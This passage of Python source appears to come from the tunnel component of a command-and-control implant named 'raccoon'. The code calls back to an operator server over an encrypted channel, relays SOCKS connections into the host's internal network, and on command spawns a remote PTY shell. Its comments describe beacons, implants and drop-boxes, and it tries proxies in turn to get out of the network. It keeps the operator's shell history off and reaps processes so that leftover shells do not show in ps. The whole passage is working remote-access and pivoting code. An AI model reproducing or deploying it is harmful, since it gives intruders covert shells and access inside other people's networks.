            "connected": connected,
            "sessions": sessions,
            "carried": carried,
            "egress": egress,
            "crypto": self._crypto_path(),
            "slow_crypto_allowed": self.allow_slow_crypto,
        }

    # ── the command channel ──

    def _control_session(self) -> None:
        """One command channel, from the handshake to its last frame."""
        sock = self._dial(self.port)
        channel = None
        keeper = None
        try:
            noise = self._handshake(
                sock, encode_message(MSG_HELLO, self._hello()))
            channel = _TunnelChannel(sock, noise)
            with self._lock:
                self._channel = channel
                self._connected = True
                # Reset here and not on the dial: a connection that
                # authenticated is what proves the way out works, and a
                # TCP connect that is accepted and then refused would
                # otherwise reset the backoff on every attempt.
                self._failures = 0
            logger.info("tunnel: endpoint %r registered with %s:%d over %s",
                        self.identity, self.server, self.port, self._egress())
            keeper = threading.Thread(target=self._keepalive_loop,
                                      args=(channel,), name="tunnel-keepalive",
                                      daemon=True)
            try:
                keeper.start()
            except RuntimeError as exc:
                # The process has no more threads to give. Not fatal: the
                # server pings this end too and a PONG is answered from
                # the loop below, so the channel survives without a
                # keep-alive of its own -- it just takes the server's
                # idle timeout rather than ours to notice a dead link.
                keeper = None
                logger.warning("tunnel: no thread for the keep-alive (%s); "
                               "relying on the server's", exc)
            self._control_loop(channel)
        finally:
            with self._lock:
                self._connected = False
                self._channel = None
            if channel is not None:
                channel.close()
            else:
                _shut_socket(sock)
            if keeper is not None:
                keeper.join(timeout=_TUNNEL_JOIN_TIMEOUT)

    def _hello(self) -> dict:
        """The HELLO body: which build this is, and what host it is on.

        `identity` is asserted as well as proved, because the server
        refuses a connection whose HELLO disagrees with the PSK that
        authenticated it: a build free to claim another's identity would
        be a SOCKS port pointing at a different network than the operator
        believes. `implant_id` is sent only when the config or the
        `_TUNNEL_IMPLANT_ENV` variable a beacon sets supplies one -- an
        endpoint started from systemd has neither, has no beacon above it,
        and the server reports that as unlinked rather than hiding the row.

        `crypto` is here because it is the one performance fact that
        never leaves this host otherwise, and the panel is where it is
        read. An endpoint running on the pure-Python cipher -- which
        takes an explicit override to reach -- moves roughly 50-200 KB/s,
        and "a scan through this tunnel is slow" is otherwise debugged as
        a fault in the target's own network for an afternoon. The server
        knows its own path and cannot know this one.

        `features` is what this build can do besides relay, so the server
        can tell an endpoint that has a shell from one built before it
        did. A HELLO without the field is a build that predates it.

        `standalone` rides the same list because the endpoint process is
        the only place that knows it has no beacon above it: the server
        sees only "no fleet agent is linked", which is equally true of a
        laptop whose beacon has not checked in yet. It is an announcement
        and not a capability, and an endpoint that predates it simply
        omits it, which reads as "not known to be a drop-box" rather than
        as a claim that it is not.

        `history` and `history_detail` are what a session on this host
        would do about the operator's command history, from
        `_history_guard`: `"off"` and `""`, or `"weak"` and the reason.
        Reported here, once, because what reads it is a panel looking at
        this endpoint's row rather than at a session, and a page that
        cannot ask states a constant instead -- which was wrong on every
        host whose login shell is not bash. The guard is remembered as
        well as sent: half of it can go stale while this endpoint stays
        connected, and a session whose guard no longer matches what was
        reported is refused rather than run under it. See
        `_HistoryGuardChanged`.
        """
        guard, weaker = _history_guard()
        features = list(TUNNEL_FEATURES)
        if self.standalone:
            features.append(TUNNEL_FEATURE_STANDALONE)
        body = {"identity": self.identity,
                "hostname": platform.node(),
                "os": "%s %s" % (platform.system(), platform.release()),
                "user": _process_user(),
                "history": guard,
                "history_detail": weaker,
                "crypto": self._crypto_path(),
                "features": features}
        if self.implant_id:
            body["implant_id"] = self.implant_id
        # Last, so that what is remembered is what is about to be sent and
        # nothing after this line can make the two differ.
        with self._lock:
            self._reported_history = (guard, weaker)
        return body

    def _control_loop(self, channel: _TunnelChannel) -> None:
        """Read and act on command messages until the channel ends."""
        sock = channel.sock
        # A poll, not the idle timeout: the deadline is measured against
        # `last_seen` below so that `stop` does not have to wait one out.
        poll = min(_CONTROL_POLL, self.keepalive_interval)
        sock.settimeout(poll)
        while not self._stop.is_set():
            try:
                waiting = _bytes_waiting(sock)
            except socket.timeout:
                if time.monotonic() - channel.last_seen < self.idle_timeout:
                    continue
                # Not an error and not a malformed peer: nothing has
                # arrived for three keep-alives, so the server is gone.
                logger.info("tunnel: %s:%d went quiet for %.1fs; dialling "
                            "again", self.server, self.port, self.idle_timeout)
                return
            except OSError as exc:
                logger.debug("tunnel: the command channel ended: %s", exc)
                return
            if not waiting:
                # A FIN between frames: an orderly teardown, and the only
                # way to tell it from a truncated frame, which `read_frame`
                # reports with the same exception type.
                logger.info("tunnel: %s:%d closed the command channel",
                            self.server, self.port)
                return
            try:
                frame = read_frame(sock)
            except socket.timeout:
                # Bytes arrived and then stopped mid-frame. Bounded by the
                # poll above, and dropped rather than waited on.
                logger.debug("tunnel: %s:%d stalled mid-frame",
                             self.server, self.port)
                return
            except OSError as exc:
                logger.debug("tunnel: the command channel ended: %s", exc)
                return
            except ValueError as exc:
                # Reached only with bytes in hand, so this is a frame that
                # was wrong rather than a peer that left.
                logger.warning("tunnel: a malformed frame from %s:%d: %s",
                               self.server, self.port, exc)
                return
            try:
                payload = channel.noise.decrypt(frame)
            except ValueError as exc:
                # Noise §5.1: abandon the session after a decrypt failure.
                # `NoiseSession` leaves that policy to its caller, which is
                # here, so the connection goes.
                logger.warning("tunnel: a frame from %s:%d did not "
                               "authenticate (%s); dropping the channel",
                               self.server, self.port, exc)
                return
            try:
                kind, body = decode_message(payload)
            except ValueError as exc:
                logger.warning("tunnel: an undecodable message from %s:%d: "
                               "%s", self.server, self.port, exc)
                return
            channel.touch()
            if kind == MSG_OPEN_RELAY:
                self._spawn_relay(body)
            elif kind == MSG_OPEN_SHELL:
                self._spawn_shell(body)
            elif kind == MSG_PING:
                try:
                    channel.send(MSG_PONG, {})
                except (OSError, ValueError) as exc:
                    logger.debug("tunnel: could not answer a PING: %s", exc)
                    return
            elif kind == MSG_PONG:
                continue
            elif kind == MSG_CLOSE:
                logger.info("tunnel: %s:%d asked to close the command "
                            "channel", self.server, self.port)
                return
            else:
                # HELLO and RELAY both mean the far end has lost track of
                # which direction it is talking in.
                logger.warning("tunnel: %s:%d sent %s on an established "
                               "channel", self.server, self.port,
                               MESSAGE_KIND_NAMES.get(kind, kind))
                return

    def _keepalive_loop(self, channel: _TunnelChannel) -> None:
        """Send a PING when nothing has arrived for a keep-alive interval.

        The server pings too, and either side's PING is answered with a
        PONG by the other, so one interval of silence in either direction
        is enough to find a connection that has died without a FIN -- a
        proxy that recycled an idle tunnel, a NAT that dropped the
        mapping. A thread of its own rather than the command loop's poll,
        so a slow frame cannot delay the clock, and it is why
        `_TunnelChannel.send` holds a lock.
        """
        tick = max(_KEEPALIVE_TICK_FLOOR,
                   min(_KEEPALIVE_TICK_CEILING, self.keepalive_interval / 2.0))
        try:
            while not self._stop.wait(tick):
                if channel.closed:
                    return
                now = time.monotonic()
                if (now - channel.last_seen < self.keepalive_interval
                        or now - channel.last_ping < self.keepalive_interval):
                    continue
                channel.last_ping = now
                try:
                    channel.send(MSG_PING, {})
                except (OSError, ValueError) as exc:
                    # The command loop owns the reconnect; closing the
                    # socket is what tells it to let go.
                    logger.debug("tunnel: keep-alive failed: %s", exc)
                    channel.close()
                    return
        except Exception:
            logger.exception("tunnel: unexpected error in the keep-alive")
            channel.close()

    def _retry_sleep(self) -> None:
        """Wait before dialling again, on the beacon's own backoff shape.

        `_stop.wait` rather than `time.sleep`, so a `stop` does not have
        to sit out a delay that reaches five minutes.
        """
        delay = min(_TUNNEL_RETRY_BASE * (1.5 ** self._failures),
                    _TUNNEL_RETRY_CEILING)
        delay += random.uniform(0, delay * 0.2)
        logger.debug("tunnel: next attempt in %.1fs (failures=%d)",
                     delay, self._failures)
        self._stop.wait(delay)

    # ── relays ──

    def _spawn_relay(self, body: dict) -> None:
        """Dial the relay the server has just asked for, on its own thread.

        The port in the message is **not** where the relay goes. The
        server names the port it bound locally, and that is only the port
        this host can reach when nothing sits in between: behind a
        redirector, a NAT or any port translation, the configured port is
        443 and the server's own is something else, so dialling what was
        advertised would fail every relay while the command channel
        stayed healthy -- the panel reading `connected` and every session
        timing out. The port this endpoint was configured with is the one
        that demonstrably works, because the handshake that carried this
        message came back through it. One destination is also what makes
        a single `CONNECT` rule enough, which is the whole reason the
        protocol has one port. So the field is read and logged when it
        differs, and never acted on.
        """
        token = body.get("token")
        advertised = body.get("port")
        if not isinstance(token, str) or not token:
            logger.warning("tunnel: an OPEN_RELAY carrying no token; ignored")
            return
        if advertised != self.port:
            logger.debug("tunnel: an OPEN_RELAY advertised port %r; this "
                         "endpoint dials its configured %d",
                         advertised, self.port)
        thread = threading.Thread(target=self._relay, args=(token,),
                                  name="tunnel-relay", daemon=True)
        with self._lock:
            self._relay_threads = [t for t in self._relay_threads
                                   if t.is_alive()]
            self._relay_threads.append(thread)
        try:
            thread.start()
        except RuntimeError as exc:
            # The process has no more threads to give. The operator's end
            # is told by the session never pairing, which is what it is
            # already waiting on.
            with self._lock:
                if thread in self._relay_threads:
                    self._relay_threads.remove(thread)
            logger.warning("tunnel: no thread could be started for a relay: "
                           "%s", exc)

    def _relay(self, token: str) -> None:
        """One relay: dial the same port, claim it with the token, serve it."""
        sock = None
        try:
            sock = self._dial(self.port)
            self._register_socket(sock)
            noise = self._handshake(
                sock, encode_message(MSG_RELAY, {"token": token}))
            self._serve_relay(sock, noise)
        except (OSError, ValueError) as exc:
            # A relay that could not be dialled, a token the server no
            # longer holds, a frame that did not authenticate, a session
            # the operator closed: all of it costs this one relay, and the
            # operator's end learns of it from the session never pairing
            # or from the stream ending.
            logger.info("tunnel: a relay to %s:%d ended: %s",
                        self.server, self.port, exc)
        except Exception:
            logger.exception("tunnel: unexpected error on a relay")
        finally:
            if sock is not None:
                self._forget_socket(sock)
                _shut_socket(sock)

    def _serve_relay(self, sock: socket.socket, noise: NoiseSession) -> None:
        """Read the one SOCKS request this relay carries, and answer it.

        No `_bytes_waiting` peek here, unlike the command loop: at this
        point in the protocol the operator's end owes exactly one request,
        so an orderly FIN and a truncated frame mean the same thing -- the
        session is over before it began -- and both end this relay. The
        distinction is only worth making where it changes what is done.
        """
        sock.settimeout(self.connect_timeout)
        # A ValueError from either call is a frame that did not
        # authenticate or a request that was not one; the caller closes
        # the connection over it, which is Noise §5.1 where the policy
        # was deferred to.
        cmd, atyp, address, port = decode_socks_request(
            noise.decrypt(read_frame(sock)))
        # The request's own address type is not acted on: the codec is the
        # authority on it and refuses one it does not know, and the type
        # in the reply is the family of the socket actually opened, which
        # is not always the family that was asked for -- a name can
        # resolve to either.
        target = "%s:%d" % (address, port)
        logger.debug("tunnel: a relay asked for %s to %s (%s)",
                     SOCKS_COMMAND_NAMES.get(cmd, cmd), target,
                     SOCKS_ADDRESS_TYPE_NAMES.get(atyp, atyp))
        if not socks_command_supported(cmd):
            # BIND and UDP ASSOCIATE decode so that they can be refused
            # properly: at the operator's end a parse error is
            # indistinguishable from a dead tunnel.
            logger.info("tunnel: the operator asked for %s to %s, which an "
                        "endpoint does not serve",
                        SOCKS_COMMAND_NAMES.get(cmd, cmd), target)
            self._reply(sock, noise, REPLY_COMMAND_NOT_SUPPORTED)
            return
        try:
            peer = self._dial_target(address, port, self.connect_timeout)
        except (OSError, ValueError) as exc:
            reply = _socks_reply_for_error(exc)
            logger.info("tunnel: could not reach %s (%s); answering %s",
                        target, exc, SOCKS_REPLY_NAMES.get(reply, reply))
            self._reply(sock, noise, reply)
            return
        self._register_socket(peer)
        try:
            atyp_out, bound, bound_port = _bound_socks_address(peer)
            # The reply is a frame of its own and carries nothing else.
            # The operator's end reads it with one `recv_message` and
            # refuses a frame that is not exactly a reply, so a target
            # that speaks first -- and most do -- must not have its first
            # bytes coalesced into this one.
            self._reply(sock, noise, REPLY_SUCCEEDED, atyp_out, bound,
                        bound_port)
            self._count_session(1)
            try:
                logger.info("tunnel: carrying %s", target)
                self._bridge(sock, noise, peer)
            finally:
                self._count_session(-1)
        finally:
            self._forget_socket(peer)
            _shut_socket(peer)

    def _reply(self, sock: socket.socket, noise: NoiseSession, reply: int,
               atyp: int = ATYP_IPV4, address: str = "0.0.0.0",
               port: int = 0) -> None:
        """One SOCKS reply, as its own frame."""
        write_frame(sock,
                    noise.encrypt(encode_socks_reply(reply, atyp, address,
                                                     port)))

    def _dial_target(self, address: str, port: int,
                     timeout: float) -> socket.socket:
        """One TCP connection into the network this endpoint sits in.

        The single place this class touches the target network, which is
        also what makes it the one seam a test can stand in for a
        condition a host cannot be made to produce on demand.
        `create_connection` resolves a name and tries every address it is
        given, which is what makes `ATYP=3` work and what reaches an IPv6
        target wherever the host has a route to one.
        """
        return socket.create_connection((address, port), timeout=timeout)

    def _bridge(self, relay: socket.socket, noise: NoiseSession,
                peer: socket.socket) -> None:
        """Carry bytes until either side is finished.

        Neither descriptor has a timeout here. An idle session is an
        ordinary thing -- a target that speaks first, an operator's shell
        waiting on a prompt -- and `stop` unparks both directions by
        shutting their descriptors down instead.

        Each socket has exactly one writer, which is why neither direction
        needs the lock the command channel has. This thread wrote the
        reply and then carries the target's bytes to the relay, so it is
        the only writer on the relay socket; the thread started here is
        the only writer on the target socket. No reply is ever sent after
        this point, which is what makes that hold.
        """
        relay.settimeout(None)
        peer.settimeout(None)
        back = threading.Thread(target=self._to_target,
                                args=(relay, noise, peer),
                                name="tunnel-relay-in", daemon=True)
        try:
            back.start()
        except RuntimeError as exc:
            # A one-way proxy is worse than none, so the session ends
            # here: the caller closes both sockets and the operator sees
            # the stream go.
            logger.warning("tunnel: could not start the return direction of "
                           "a relay; closing it: %s", exc)
            return
        try:
            self._to_relay(relay, noise, peer)
        finally:
            # Both descriptors before the join: the other thread may be
            # parked in a read or in a send that TCP backpressure has
            # stopped, and neither wakes on its own.
            _shutdown_socket(relay)
            _shutdown_socket(peer)
            back.join(timeout=_TUNNEL_JOIN_TIMEOUT)

    def _to_relay(self, relay: socket.socket, noise: NoiseSession,
                  peer: socket.socket) -> None:
        """The target's bytes, toward the operator."""
        while True:
            try:
                data = peer.recv(_TUNNEL_CHUNK)
            except OSError:
                return
            if not data:
                # The target is finished, so the session is: whichever
                # direction ends first ends it, because a SOCKS proxy that
                # kept half of one open would leave the operator's tool
                # waiting on a target that has gone.
                return
            try:
                write_frame(relay, noise.encrypt(data))
            except (OSError, ValueError):
                return

    def _to_target(self, relay: socket.socket, noise: NoiseSession,
                   peer: socket.socket) -> None:
        """The operator's bytes, toward the target."""
        try:
            self._to_target_loop(relay, noise, peer)
        finally:
            # This direction ending ends the session, as the other one
            # does: the operator's port closes both of its directions
            # together, so a half-open relay here would carry nothing and
            # would hold a thread until the target happened to close.
            _shutdown_socket(relay)
            _shutdown_socket(peer)

    def _to_target_loop(self, relay: socket.socket, noise: NoiseSession,
                        peer: socket.socket) -> None:
        while True:
            try:
                if not _bytes_waiting(relay):
                    # A FIN between frames: the operator's end is done.
                    # The peek is what keeps that ordinary teardown out of
                    # the warning below, since `read_frame` reports it
                    # with the same exception as a truncated frame.
                    return
                frame = read_frame(relay)
            except OSError:
                return
            except ValueError as exc:
                logger.warning("tunnel: a relay frame was malformed (%s); "
                               "the session is over", exc)
                return
            try:
                data = noise.decrypt(frame)
            except ValueError as exc:
                # Noise §5.1 again, on the relay this time.
                logger.warning("tunnel: a relay frame did not authenticate "
                               "(%s); the session is over", exc)
                return
            try:
                peer.sendall(data)
            except OSError:
                return

    # ── a PTY session ──

    def _spawn_shell(self, body: dict) -> None:
        """Dial the shell session the server has just asked for, on a thread.

        A sibling of `_spawn_relay`, and the same two rules: the port in
        the message is read, logged when it differs and never acted on,
        for the reason that method's docstring gives at length; and a
        thread the process cannot give is a degraded session rather than
        an exception, because the operator's end is already waiting on a
        session that will now simply never pair.

        What is *not* here is the session cap. It is applied in
        `_serve_shell`, after the dial and the claim, because a refusal
        has to arrive as text on the stream the operator is watching: an
        attach refused before its stream existed looks exactly like a
        tunnel that has stopped working, which is the one diagnosis this
        feature must not hand anybody.
        """
        token = body.get("token")
        advertised = body.get("port")
        if not isinstance(token, str) or not token:
            logger.warning("tunnel: an OPEN_SHELL carrying no token; ignored")
            return
        if advertised != self.port:
            logger.debug("tunnel: an OPEN_SHELL advertised port %r; this "
                         "endpoint dials its configured %d",
                         advertised, self.port)
        cols = _shell_geometry(body.get("cols"), SHELL_DEFAULT_COLS)
        rows = _shell_geometry(body.get("rows"), SHELL_DEFAULT_ROWS)
        thread = threading.Thread(target=self._shell, args=(token, cols, rows),
                                  name="tunnel-shell", daemon=True)
        with self._lock:
            self._relay_threads = [t for t in self._relay_threads
                                   if t.is_alive()]
            self._relay_threads.append(thread)
        try:
            thread.start()
        except RuntimeError as exc:
            with self._lock:
                if thread in self._relay_threads:
                    self._relay_threads.remove(thread)
            logger.warning("tunnel: no thread could be started for a shell "
                           "session: %s", exc)

    def _shell(self, token: str, cols: int, rows: int) -> None:
        """One shell session: dial the same port, claim it, serve it."""
        sock = None
        try:
            sock = self._dial(self.port)
            self._register_socket(sock)
            noise = self._handshake(
                sock, encode_message(MSG_SHELL, {"token": token}))
            self._serve_shell(sock, noise, cols, rows)
        except (OSError, ValueError) as exc:
            # As in `_relay`: a session that could not be dialled, a token
            # the server no longer holds, a frame that did not
            # authenticate, an operator who closed their terminal. All of
            # it costs this one session and is logged, and never the
            # endpoint.
            logger.info("tunnel: a shell session to %s:%d ended: %s",
                        self.server, self.port, exc)
        except Exception:
            logger.exception("tunnel: unexpected error on a shell session")
        finally:
            if sock is not None:
                self._forget_socket(sock)
                _shut_socket(sock)

    def _serve_shell(self, sock: socket.socket, noise: NoiseSession,
                     cols: int, rows: int) -> None:
        """Open a PTY, start a shell on it, and carry it until it ends.

        Where `_serve_relay` reads a SOCKS request and answers it, this
        reads nothing: after the claim the stream is already the
        terminal's, and the operator's first byte is input for the shell.
        The two refusals that remain are written as plain text for the
        same reason -- a terminal is what is reading them.

        The child is started so that it leads a session of its own and
        owns the terminal: through `setsid -c` where the host has it, and
        otherwise with `start_new_session=True` and no controlling
        terminal, which `_SETSID_PATHS` sets out at length. Either way the
        pid is the group id, which is what the teardown signals: what an
        operator leaves behind is as likely to be a `tcpdump` they started
        as the shell itself.

        The slave is closed here the moment the child holds its own copy,
        because the master reports the child's exit -- `EIO`, or an empty
        read -- only once nothing else has the slave open; a parent that
        kept it would park the output pump for ever on a shell that had
        already gone.

        Everything is undone in the `finally`, including on a thread that
        could not be started: no child process and no descriptor may
        outlive this method.
        """
        try:
            pty_mod, fcntl_mod, termios_mod, select_mod, signal_mod = (
                _shell_modules())
        except ImportError as exc:
            self._refuse_shell(
                sock, noise,
                "this host cannot open a terminal session (%s). A shell "
                "session needs a POSIX pty, which this build's host does "
                "not have." % exc)
            return
        if not self._take_shell_slot():
            self._refuse_shell(
                sock, noise,
                "this endpoint already carries %d shell sessions, which is "
                "all it will hold at once. Close one and attach again."
                % _SHELL_MAX_SESSIONS)
            return
        master = None
        slave = None
        child_fds = ()
        child = None
        try:
            master, slave = pty_mod.openpty()
            # Non-blocking from here on, in both directions. Either call
            # on a master can block for as long as the child chooses --
            # see `_write_all` for the input queue, which is the one that
            # bites -- and both pumps wait in `select` instead, where the
            # end of the session is visible.
            os.set_blocking(master, False)
            with self._lock:
                reported = self._reported_history
            try:
                argv, env, child_fds = _shell_invocation(cols, rows, reported)
            except _HistoryGuardChanged as exc:
                # The guard was reported once, at connect, and this host
                # has since answered differently. Refused rather than
                # served: a panel is showing the reported answer to an
                # operator, and a session that quietly contradicts it is
                # the whole reason that answer is reported at all.
                # In the page's words: `weak` is the code's, and the
                # operator has only ever been shown "not guaranteed off".
                said = {"off": "off", "weak": "not guaranteed off"}
                was, why_was = exc.reported
                now, why_now = exc.now
                self._refuse_shell(
                    sock, noise,
                    "no session was started, because what a session here "
                    "would do about command history has changed since the "
                    "tunnel connected, and what the interface shows about "
                    "it is out of date. It was told history is %s%s; a "
                    "session now would have history %s%s. The answer is "
                    "reported again only when the tunnel itself "
                    "reconnects: in the tunnel panel, Stop this endpoint "
                    "and, once it shows stopped, Start it, one check-in "
                    "each; stopping it ends every session and proxy on "
                    "this endpoint, not just this one. Closing this view "
                    "and opening another shell "
                    "does not do it, because a shell rides the channel "
                    "that is already up."
                    % (said.get(was, was),
                       " (%s)" % why_was if why_was else "",
                       said.get(now, now),
                       " (%s)" % why_now if why_now else ""))
                return
            except _HistoryPipeError as exc:
                # Only this one: see `_shell_invocation`. Any other
                # `OSError` from there takes the generic refusal below.
                # This one names history, because "could not start"
                # would leave the operator to guess what was being
                # protected.
                if exc.errno in (errno.EMFILE, errno.ENFILE):
                    advice = ("The host is out of file descriptors; "
                              "attach again once some are free.")
                else:
                    advice = "Attach again."
                self._refuse_shell(
                    sock, noise,
                    "no session was started, because the pipe that keeps "
                    "its command history off could not be set up (%s) "
                    "and a session without it could record what you "
                    "type. %s" % (exc, advice))
                return
            program = argv[0]
            leader = _setsid_program()
            if leader:
                argv = [leader, "-c"] + argv
            else:
                logger.info(
                    "tunnel: no setsid on this host, so a shell session's "
                    "terminal is not its controlling terminal: job control "
                    "is off and ^C reaches readline rather than the "
                    "running command")
            child = subprocess.Popen(argv, stdin=slave, stdout=slave,
                                     stderr=slave, cwd=_SHELL_CWD, env=env,
                                     start_new_session=not leader,
                                     pass_fds=child_fds)
            _close_fd(slave)
            slave = None
            for fd in child_fds:
                _close_fd(fd)
            child_fds = ()
            fcntl_mod.ioctl(master, termios_mod.TIOCSWINSZ,
                            struct.pack("HHHH", rows, cols, 0, 0))
        except (OSError, ValueError) as exc:
            # A host out of descriptors or ptys, or a shell that is not
            # where every POSIX host keeps one.
            self._refuse_shell(sock, noise,
                               "this host could not start a terminal "
                               "session (%s)." % exc)
        else:
            logger.info("tunnel: a shell session opened: %s, %dx%d, pid %d",
                        program, cols, rows, child.pid)
            self._count_session(1)
            try:
                self._shell_bridge(sock, noise, master, select_mod)
            finally:
                self._count_session(-1)
        finally:
            for fd in child_fds:
                _close_fd(fd)
            if slave is not None:
                _close_fd(slave)
            if child is not None:
                self._end_shell(child, signal_mod)
            if master is not None:
                _close_fd(master)
            self._drop_shell_slot()

    def _shell_bridge(self, sock: socket.socket, noise: NoiseSession,
                      master: int, select_mod) -> None:
        """Carry bytes until either the stream or the shell is finished.

        `_bridge`'s shape with the target socket replaced by the PTY
        master, and its invariant too: exactly one thread writes each
        descriptor, so neither direction needs the lock the command
        channel has. This thread is the only writer on the master; the
        thread started here is the only writer on the stream.

        The stream has no timeout, as in a relay -- an idle session is an
        ordinary thing, which is most of what a shell session is. The
        master cannot be unparked by a shutdown the way a socket can, so
        the two directions share an event instead: whichever finishes
        first sets it, and the other sees it within `_SHELL_POLL`. That is
        what keeps either pump from sitting in a call on the master while
        the session is over -- which would end with a join that timed out
        and a caller closing a master another thread is still parked in,
        the one way a descriptor number gets reused underneath somebody.
        """
        sock.settimeout(None)
        ended = threading.Event()
        back = threading.Thread(target=self._from_pty,
                                args=(sock, noise, master, ended, select_mod),
                                name="tunnel-shell-out", daemon=True)
        try:
            back.start()
        except RuntimeError as exc:
            # A session an operator can type into and see nothing from is
            # worse than none, so it ends here: the caller reaps the child
            # and closes the master, and the stream goes with it.
            logger.warning("tunnel: could not start the output direction of "
                           "a shell session; closing it: %s", exc)
            return
        try:
            self._to_pty(sock, noise, master, ended, select_mod)
        finally:
            # The event before the join, for the master, and the shutdown
            # for the stream: the other thread may be parked in either.
            ended.set()
            _shutdown_socket(sock)
            back.join(timeout=_TUNNEL_JOIN_TIMEOUT)

    def _from_pty(self, sock: socket.socket, noise: NoiseSession, master: int,
                  ended: threading.Event, select_mod) -> None:
        """The shell's output, toward the operator."""
        try:
            while not ended.is_set() and not self._stop.is_set():
                try:
                    readable = select_mod.select([master], [], [],
                                                 _SHELL_POLL)[0]
                except OSError:
                    return
                if not readable:
                    continue
                try:
                    data = os.read(master, _TUNNEL_CHUNK)
                except BlockingIOError:
                    # Readiness is not a reservation, and the master is
                    # non-blocking: another pass.
                    continue
                except OSError as exc:
                    # `EIO` on a master is the child having gone: that is
                    # how a slave with no process left on it reads on
                    # Linux, where elsewhere it is an empty read. Both
                    # end the session.
                    if exc.errno != errno.EIO:
                        logger.debug("tunnel: a shell session's terminal "
                                     "ended: %s", exc)
                    return
                if not data:
                    return
                try:
                    write_frame(sock, noise.encrypt(data))
                except (OSError, ValueError):
                    return
        finally:
            # This direction ending ends the session, as in a relay: a
            # shell the operator can no longer see is not a session.
            ended.set()
            _shutdown_socket(sock)

    def _to_pty(self, sock: socket.socket, noise: NoiseSession, master: int,
                ended: threading.Event, select_mod) -> None:
        """The operator's keystrokes, toward the shell."""
        try:
            self._to_pty_loop(sock, noise, master, ended, select_mod)
        finally:
            ended.set()
            _shutdown_socket(sock)

    def _to_pty_loop(self, sock: socket.socket, noise: NoiseSession,
                     master: int, ended: threading.Event, select_mod) -> None:
        def live():
            """Whether this session is still worth a byte on the master.

            The flags, and the stream. While this thread is inside the
            write loop it is not the one reading the socket, and the
            other direction only touches it when the shell produces
            output -- which a session blocked on a silent command does
            not. So an operator who has gone is visible here and nowhere
            else, and `_bytes_waiting`'s peek is how: readable with
            nothing behind it is a FIN.
            """
            if ended.is_set() or self._stop.is_set():
                return False
            try:
                if not select_mod.select([sock], [], [], 0)[0]:
                    return True
                return _bytes_waiting(sock)
            except OSError:
                return False

        while live():
            try:
                if not _bytes_waiting(sock):
                    # A FIN between frames: the operator's terminal is
                    # gone. The peek is what keeps that ordinary ending
                    # out of the warning below, exactly as in a relay.
                    return
                frame = read_frame(sock)
            except OSError:
                return
            except ValueError as exc:
                logger.warning("tunnel: a shell frame was malformed (%s); "
                               "the session is over", exc)
                return
            try:
                data = noise.decrypt(frame)
            except ValueError as exc:
                # Noise §5.1, on a shell session this time.
                logger.warning("tunnel: a shell frame did not authenticate "
                               "(%s); the session is over", exc)
                return
            try:
                if not _write_all(master, data, live, select_mod):
                    return
            except OSError:
                return

    def _refuse_shell(self, sock: socket.socket, noise: NoiseSession,
                      reason: str) -> None:
        """One line of readable text on the stream, and nothing else.

        Text and not a message kind: what is at the other end of this
        stream is the operator's terminal, so a sentence is the only
        refusal they can read -- and a terminal in raw mode needs the
        carriage return. Every refusal says what happened and what to do
        about it; none of them is a stack trace.
        """
        logger.info("tunnel: refusing a shell session: %s", reason)
        try:
            write_frame(sock,
                        noise.encrypt(("raccoon: %s\r\n" % reason)
                                      .encode("utf-8")))
        except (OSError, ValueError) as exc:
            logger.debug("tunnel: the refusal could not be written: %s", exc)

    def _end_shell(self, child: "subprocess.Popen", signal_mod) -> None:
        """Hang the session up, kill what is left of it, and reap it.

        The process group and not the process: the child leads a session
        of its own on both of `_serve_shell`'s paths -- `setsid(1)`
        `exec`s in place rather than forking, so once it has run, the pid
        `Popen` returned is the session leader and the group id on either
        path -- and an operator's `tcpdump` is in that group too.
        `SIGHUP` first, because losing a terminal is what a hangup is and
        an interactive shell exits on it after hanging up its own jobs;
        `SIGKILL` after `_SHELL_TERM_GRACE`, because a session whose
        stream has gone has nothing left to negotiate with.

        "Once it has run" is a real window: between `Popen` returning and
        the wrapper reaching `setsid()`, the pid leads no group and
        `killpg` answers `ESRCH`, which `_signal_shell` logs and swallows.
        It is survivable rather than guarded against, because the session
        cannot have carried a byte that early and because closing the
        master below hangs up the terminal on exactly the path that has
        one. The reap then collects the child whichever signal ended it.

        Reaped before returning -- `Popen.wait` is `waitpid` -- because a
        zombie root shell in the beacon's process table is the same
        finding as a live one to anybody reading `ps`, and nothing can
        clear it remotely afterwards.
        """
        pid = child.pid
        if child.poll() is None:
            self._signal_shell(pid, signal_mod.SIGHUP)
            try:
                child.wait(timeout=_SHELL_TERM_GRACE)
            except subprocess.TimeoutExpired:
                logger.info("tunnel: a shell session's process group %d did "
                            "not go on SIGHUP; killing it", pid)
                self._signal_shell(pid, signal_mod.SIGKILL)
        try:
            child.wait(timeout=_SHELL_TERM_GRACE)
        except subprocess.TimeoutExpired:
            # A process in an uninterruptible syscall, which not even
            # SIGKILL moves until it returns. Said out loud rather than
            # waited on: this thread is not the place to block for ever.
            logger.warning("tunnel: a shell session's child %d could not be "
                           "reaped after SIGKILL", pid)
            return
        logger.info("tunnel: a shell session ended, child %d exit %s",
                    pid, child.returncode)

    @staticmethod
    def _signal_shell(pid: int, number: int) -> None:
        """One signal to the group `pid` leads, raising nothing.

        Safe to call twice and safe on a group that has already gone:
        the child is not reaped until `_end_shell` does it, so this pid
        cannot have been reused by somebody else in between.
        """
        try:
            os.killpg(pid, number)
        except OSError as exc:
            logger.debug("tunnel: could not signal the shell's group %d: %s",
                         pid, exc)

    def _take_shell_slot(self) -> bool:
        """Reserve one of the `_SHELL_MAX_SESSIONS` slots, or refuse."""
        with self._lock:
            if self._shells >= _SHELL_MAX_SESSIONS:
                return False
            self._shells += 1
            return True

    def _drop_shell_slot(self) -> None:
        with self._lock:
            self._shells -= 1

    # ── getting out ──

    def _dial(self, port: int) -> socket.socket:
        """One TCP stream to `self.server:port`, by the first way out.

        A configured proxy, then whatever `ProxyDiscovery` finds, then
        direct. The way that worked last is tried first, so a relay does
        not re-walk the list; when that fails the whole list is walked
        again, because what broke may be the proxy rather than the tunnel.
        """
        attempts = []
        for route in self._routes():
            try:
                return self._dial_route(route, port)
            except OSError as exc:
                attempts.append("%s: %s" % (_route_name(route), exc))
        raise OSError("no way out to %s:%d -- %s"
                      % (self.server, port, "; ".join(attempts)))

    def _routes(self) -> list:
        """The ways out, in the order they are tried. `None` is direct."""
        ordered = []
        with self._lock:
            if self._route_known:
                ordered.append(self._route)
        if self.proxy_mode != "none":
            for route in self._configured_routes() + self._discovered_routes():
                if route not in ordered:
                    ordered.append(route)
        if None not in ordered:
            # Direct is always last and always tried: a proxy that has
            # stopped answering must not take the tunnel with it.
            ordered.append(None)
        return ordered

    def _configured_routes(self) -> list:
